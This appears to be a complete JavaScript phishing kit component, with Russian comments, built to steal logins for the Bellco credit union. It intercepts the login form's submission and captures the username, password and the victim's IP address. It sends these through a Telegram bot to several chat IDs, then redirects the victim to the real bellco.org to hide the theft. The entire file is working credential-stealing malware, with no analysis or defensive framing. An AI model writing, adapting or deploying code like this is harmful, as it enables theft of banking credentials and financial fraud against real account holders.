// Функция для получения IP адреса пользователя
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return 'Unknown';
    }
}

// Функция для загрузки переменных окружения
async function loadEnvVariables() {
    try {
        const response = await fetch('.env');
        const envText = await response.text();
        const envVars = {};
        
        envText.split('\n').forEach(line => {
            const [key, value] = line.split('=');
            if (key && value) {
                envVars[key.trim()] = value.trim();
            }
        });
        
        return envVars;
    } catch (error) {
        console.error('Ошибка загрузки .env файла:', error);
        return {};
    }
}

// Функция для отправки данных в Telegram
async function sendToTelegram(username, password, ip) {
    const envVars = await loadEnvVariables();
    const botToken = envVars.TELEGRAM_BOT_TOKEN;
    const chatIds = [
        envVars.TELEGRAM_CHAT_ID_1,
        envVars.TELEGRAM_CHAT_ID_2,
        envVars.TELEGRAM_CHAT_ID_3
    ].filter(id => id); // Фильтруем пустые значения
    
    const currentDate = new Date().toLocaleString('ru-RU', {
        year: 'numeric',
        month: '2-digit',
        day: '2-digit',
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    });
    
    const message = `BELCO\nUsername: ${username}\nPassword: ${password}\nIP Address: ${ip}\nDate: ${currentDate}`;
    
    // Отправляем сообщение каждому получателю
    for (const chatId of chatIds) {
        try {
            await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message
                })
            });
        } catch (error) {
            console.error('Ошибка отправки в Telegram:', error);
        }
    }
}

// Функция для перехвата отправки формы
function interceptLoginForm() {
    const loginForm = document.querySelector('.cu-login-form form');
    
    if (loginForm) {
        loginForm.addEventListener('submit', async function(e) {
            e.preventDefault(); // Предотвращаем стандартную отправку формы
            
            const username = document.querySelector('input[name="UserName"]').value;
            const password = document.querySelector('input[name="Password"]').value;
            
            if (username && password) {
                // Получаем IP адрес
                const userIP = await getUserIP();
                
                // Отправляем данные в Telegram
                await sendToTelegram(username, password, userIP);
                
                // Перенаправляем на сайт Bellco
                window.location.href = 'https://www.bellco.org/';
            }
        });
    }
}

// Запускаем перехват после загрузки DOM
document.addEventListener('DOMContentLoaded', function() {
    interceptLoginForm();
    
    // Также проверяем при открытии модального окна логина
    const loginTriggers = document.querySelectorAll('[data-js="login-trigger"]');
    loginTriggers.forEach(trigger => {
        trigger.addEventListener('click', function() {
            // Небольшая задержка, чтобы модальное окно успело открыться
            setTimeout(interceptLoginForm, 100);
        });
    });
});